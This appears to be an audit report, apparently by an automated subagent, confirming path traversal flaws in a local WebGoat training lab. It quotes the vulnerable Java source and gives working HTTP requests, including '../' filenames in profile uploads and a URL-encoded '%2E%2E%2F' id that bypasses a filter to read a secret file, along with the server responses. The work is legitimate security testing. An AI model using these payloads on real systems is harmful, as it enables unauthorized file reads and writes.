# H5 Audit — Path traversal (PathTraversal lesson)

**Hypothesis:** Path traversal profile upload/retrieval endpoints accept a filename or path parameter and do not fully constrain resolution to the intended directory, allowing reads/writes outside it.

**Auditor:** independent subagent (did not consult verifier evidence `H5.md`)

**Target:** `http://localhost:8280/WebGoat`  
**Class:** `path-traversal`  
**Location:** `lessons/pathtraversal`  
**Result:** **audited-confirmed**

---

## Independent method

1. Read source only under `targets/webgoat/.../pathtraversal/` for endpoint mappings and path construction (not lesson hints/solution panels).
2. Registered a fresh user (`audh5854`) and authenticated via session cookie.
3. Designed own payloads with auditor-specific markers (`H5AUD_*`), not copied from any prior evidence.
4. Success criteria defined before the run:
   - **Write escape:** multipart `fullName` (or upload original filename) with `../` yields a response indicating the stored path is outside the per-user directory (`lessonCompleted: true` and/or feedback path not under `.../PathTraversal/<user>/`).
   - **Read escape:** encoded `id` on random-picture returns content that is not a normal cat image (secret file payload) while raw `..` is rejected.

---

## Source observations (cold read)

`ProfileUploadBase.execute` builds the destination as:

```java
File uploadDirectory = cleanupAndCreateDirectoryForUser(username);
// ...
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```

`fullName` is not normalized/sanitized against `..` segments. `attemptWasMade` only *detects* parent-path mismatch after the write; it does not prevent the write.

`ProfileUploadRetrieval.getProfilePicture` rejects raw query strings containing `..` or `/`, then builds:

```java
new File(catPicturesDirectory, (id == null ? ... : id) + ".jpg")
```

URL-encoded traversal (`%2E%2E%2F...`) does not contain literal `..` or `/` in the query string, so the check is bypassed and `getParameter("id")` still decodes to a relative path that escapes `cats/`.

---

## Live reproduction

### Auth

- `POST /WebGoat/register.mvc` → 302 (user `audh5854`)
- `POST /WebGoat/login` → session `JSESSIONID=...`
- `GET /WebGoat/start.mvc` → 200

### Test A — profile-upload write traversal (primary)

```http
POST /WebGoat/PathTraversal/profile-upload
Content-Type: multipart/form-data
Cookie: JSESSIONID=...

uploadedFile: (body = "H5AUDITOR_MARKER_JPEG_FAKE_CONTENT_992211")
fullName: ../H5AUD_OUTSIDE
```

**Response (200):**

```json
{
  "lessonCompleted" : true,
  "feedback" : "Congratulations. You have successfully completed the assignment.",
  "assignment" : "ProfileUpload",
  "attemptWasMade" : true
}
```

### Control — same endpoint, no traversal

```http
fullName: legit_name_only
```

**Response (200):**

```json
{
  "lessonCompleted" : false,
  "feedback" : "Profile has been updated, your image is available at: \\/home\\/webgoat\\/.webgoat-2025.3\\/PathTraversal\\/audh5854\\/legit_name_only\\\"",
  "assignment" : "ProfileUpload",
  "attemptWasMade" : false
}
```

File stayed inside the intended user directory. Traversal payload did not.

### Test B — deeper write (confirms unconstrained resolution)

```http
fullName: ../../H5AUD_DEEPER
```

**Response (200):**

```json
{
  "lessonCompleted" : false,
  "feedback" : "Nice try, but the directory(\\/home\\/webgoat\\/.webgoat-2025.3\\/H5AUD_DEEPER) is incorrect, please write the file to the correct directory",
  "assignment" : "ProfileUpload",
  "attemptWasMade" : true
}
```

Path resolved to `/home/webgoat/.webgoat-2025.3/H5AUD_DEEPER` — two levels above the user upload dir. Lesson scoring rejected the parent name, but the write escaped the intended directory regardless.

### Test C — remove-user-input original filename

```http
POST /WebGoat/PathTraversal/profile-upload-remove-user-input
uploadedFileRemoveUserInput: filename=../H5AUD_FNAME
```

**Response (200):** `lessonCompleted: true`, assignment `ProfileUploadRemoveUserInput`.

### Test D — random-picture read traversal (encoded bypass)

```http
GET /WebGoat/PathTraversal/random-picture?id=%2E%2E%2F%2E%2E%2Fpath-traversal-secret
```

**Response (200, Content-Type: image/jpeg, 63 bytes body):**

```
You found it submit the SHA-512 hash of your username as answer
```

### Test D control — raw `..` blocked

```http
GET /WebGoat/PathTraversal/random-picture?id=../../path-traversal-secret
```

**Response (400):** `Illegal characters are not allowed in the query params`

Filter is incomplete: encoding bypasses it while still allowing path escape.

---

## Verdict

**audited-confirmed.** Independently reproduced path traversal on both write (`profile-upload` / `profile-upload-remove-user-input` via `fullName` or original filename) and read (`random-picture` via URL-encoded `id`). Control requests without traversal stay inside intended directories; crafted `../` and `%2E%2E%2F` payloads resolve outside them, with concrete response paths and secret-file content observed.
